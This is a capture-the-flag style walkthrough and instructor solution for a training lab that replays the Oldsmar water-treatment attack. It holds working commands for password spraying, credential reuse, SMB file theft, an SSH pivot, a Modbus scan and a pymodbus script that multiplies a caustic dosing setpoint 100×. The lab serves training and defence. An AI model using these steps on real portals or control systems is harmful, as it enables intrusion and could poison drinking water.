# Operation ClearWater — Walkthrough / Testing Guide

A full, verified playthrough of Campaign 1 from an attacker Kali box. Use it to
test the deployment end-to-end, or as the instructor reference solution.

> Spoiler warning: this is the full solution. Players should get tasks + graduated
> hints from the platform (`content/TASKS.md`) instead.

Throughout, **`LAB_IP`** = the IP `./deploy.sh` printed (your Ubuntu host IP).
Flags are `ICSSI{...}`.

---

## 0. Point Kali at the lab

```bash
sudo sh -c 'echo "nameserver LAB_IP" > /etc/resolv.conf'
nslookup www.aquapure.com           # -> LAB_IP
curl -s http://www.aquapure.com | head      # corporate site loads
```
Tools used below are stock Kali: `curl`, `hydra`/a spray loop, `ssh`, `smbclient`,
`keepassxc-cli`, `nmap`, `python3` (pymodbus) or `mbpoll`.

---

## Stage 1 — Reconnaissance  → `ICSSI{r3c0n_4qu4pur3_3mpl0y33_h4rv3st}`

Profile the company and harvest intel from the public site.

```bash
curl -s http://www.aquapure.com/team.html | grep -oE '[a-z]+\.[a-z]+@aquapure\.com' | sort -u
curl -s http://www.aquapure.com/careers.html | grep -iE 'modbus|plc|scada|rockwell|allen-bradley'
curl -s http://www.aquapure.com/robots.txt
curl -s http://www.aquapure.com/.well-known/security.txt        # leaked recon flag
```
Learn: email format `firstname.lastname@aquapure.com`, the staff list, that they
run **Modbus/Allen-Bradley/SCADA** (there is an OT environment), and grab the flag.
Build a user list:
```bash
printf '%s\n' robert.taylor michael.chen john.smith david.wilson \
  sarah.johnson emily.davis lisa.anderson james.martin > users.txt
```

## Stage 2 — Initial Access  → `ICSSI{spr4y3d_4nd_pr4y3d_v4l1d_4cc0unts}`

Password-spray the portal (one password, every user — avoids lockout). A valid
login returns an HTTP 302 redirect; failures return 401.

```bash
for u in $(cat users.txt); do
  code=$(curl -s -o /dev/null -w '%{http_code}' \
    -d "username=$u&password=Summer2025!" http://portal.aquapure.com/login)
  echo "$u -> $code"
done            # john.smith -> 302  (hit)
```
Log in (browser or curl) as `john.smith : Summer2025!` and read the dashboard
notice — it has the flag and tells you the **same creds work over SSH** to the
remote gateway `remote.aquapure.com` (SSH **port 2222**).
```bash
curl -s -c cj -d 'username=john.smith&password=Summer2025!' http://portal.aquapure.com/login >/dev/null
curl -s -b cj http://portal.aquapure.com/dashboard | grep -o 'ICSSI{[^}]*}'
```

## Stage 3 — Foothold & Discovery  → `ICSSI{f00th0ld_0n_th3_1t_w0rkst4t10n}`

Credential reuse onto the workstation:
```bash
ssh john.smith@remote.aquapure.com -p 2222          # password: Summer2025!
# on HR-WS01:
cat ~/Desktop/user_flag.txt
cat ~/Documents/README-IT.txt                       # mentions \\FILE-SRV\IT
ip -br -4 addr                                       # dual-homed: edge + 10.10.10.20 (it-lan)
```
Copy and open `~/Desktop/network_diagram.pdf` — it reveals the IT LAN, the IT/OT
firewall, the **OT subnet 10.20.30.0/24**, that only **ENG-WS01** bridges to OT,
and **FILE-SRV (10.10.10.30)**.

## Stage 4 — Lateral Movement  → `ICSSI{cr3d_r3us3_g0t_m3_t0_3ng_ws}`

FILE-SRV is only reachable **from the foothold**. From HR-WS01:
```bash
smbclient //10.10.10.30/IT -U 'john.smith%Summer2025!' -c 'ls; mget *'
```
You get `passwords.xlsx` (says engineering creds were moved to the vault),
`IT-Vault.kdbx`, and a sticky note with the master password `aquapure`.
Open the vault (on Kali, after exfil):
```bash
keepassxc-cli show -s IT-Vault.kdbx 'ENG-WS01 — David Wilson (Control Systems)'
# user david.wilson / pass Wils0n.Eng!2024 ; the flag is in the entry notes
```

## Stage 5 — Pivot to ENG-WS01

ENG-WS01 (10.10.10.40) is the only host that touches OT. Reach it through the
foothold. Cleanest one-liner using an SSH ProxyJump-style proxy:
```bash
# from Kali, chaining through the foothold (enter Summer2025! then Wils0n.Eng!2024):
ssh -J john.smith@remote.aquapure.com:2222 david.wilson@10.10.10.40
# on ENG-WS01:
cat ~/Desktop/eng_flag.txt                # ICSSI{w3lc0m3_t0_th3_0t_n3tw0rk}
ip -br -4 addr                            # dual-homed: 10.10.10.40 + 10.20.30.40
```
The desktop HMI is also viewable over VNC at `10.10.10.40:5901` (same login;
classic VNC truncates the password to 8 chars, which still authenticates).

## Stage 6 — OT Discovery + Process Understanding

```bash
# on ENG-WS01 — find the controller:
nmap -Pn -p502 --open 10.20.30.0/24       # -> 10.20.30.10  502/tcp open (mbap)
# the two halves of the puzzle:
cat ~/Projects/WestPlant/tag_database.csv | grep -i naoh   # NAOH_DOSING_SP -> 40001 / %QW0
#   open ~/Projects/WestPlant/PID_WestPlant_Dosing.pdf
```
The **P&ID** says NaOH (caustic) raises pH and there is **no high-dose interlock**
(chlorine/flow/pump are decoys). The **tag DB** maps `NAOH_DOSING_SP` to Holding
Register `40001` (HR0). Normal setpoint = 111 ppm. That register is the target.

## Stage 7 — Impact (Manipulation of Control)  → `ICSSI{0ldsm4r_r3pl4y_n40h_x100_ph_4l4rm}`

Recreate Oldsmar: drive the NaOH setpoint 100× and read the proof the controller
emits once the pH-HIGH alarm trips.

```bash
# on ENG-WS01 (pymodbus is installed there):
python3 - <<'PY'
from pymodbus.client import ModbusTcpClient
import time
c = ModbusTcpClient("10.20.30.10", port=502); c.connect()
print("baseline pH:", c.read_input_registers(address=0, count=10).registers[0]/100.0)
c.write_register(address=0, value=11100)          # HR0 / 40001 NaOH setpoint: 111 -> 11100
for _ in range(30):
    time.sleep(1)
    ir = c.read_input_registers(address=0, count=10).registers
    if ir[9] & 1:                                  # pH-HIGH alarm bit
        r = c.read_input_registers(address=50, count=48).registers
        print("pH=%.2f  FLAG=%s" % (ir[0]/100.0, bytes(x for x in r if 0<x<128).decode()))
        break
    print("pH climbing:", ir[0]/100.0)
PY
```
Or with `mbpoll`: `mbpoll -m tcp -t 4:hold -r 1 10.20.30.10 11100`, watch the HMI,
then read input registers 50+ and decode to ASCII.

**Negative control (the lesson):** writing the decoys never releases the flag —
```bash
# chlorine(HR1)/flow(HR2)/pump(HR3) extreme values -> pH stays ~7.2, no alarm, no flag
python3 -c 'from pymodbus.client import ModbusTcpClient as M; c=M("10.20.30.10",port=502); c.connect(); [c.write_register(address=a,value=v) for a,v in [(1,60000),(2,999),(3,100)]]'
```

## Debrief

Map what you did to MITRE ATT&CK + ATT&CK for ICS and the real-world controls
that stop each step (IT/OT segmentation, MFA on remote access, secret hygiene,
**setpoint bounds/interlocks**): see `content/ATTACK-MAPPING.md`.

---

### Reset between runs
```bash
./reset.sh            # NaOH setpoint -> 111, pH -> ~7.2, flag block cleared
./reset.sh --full     # recreate all containers
```
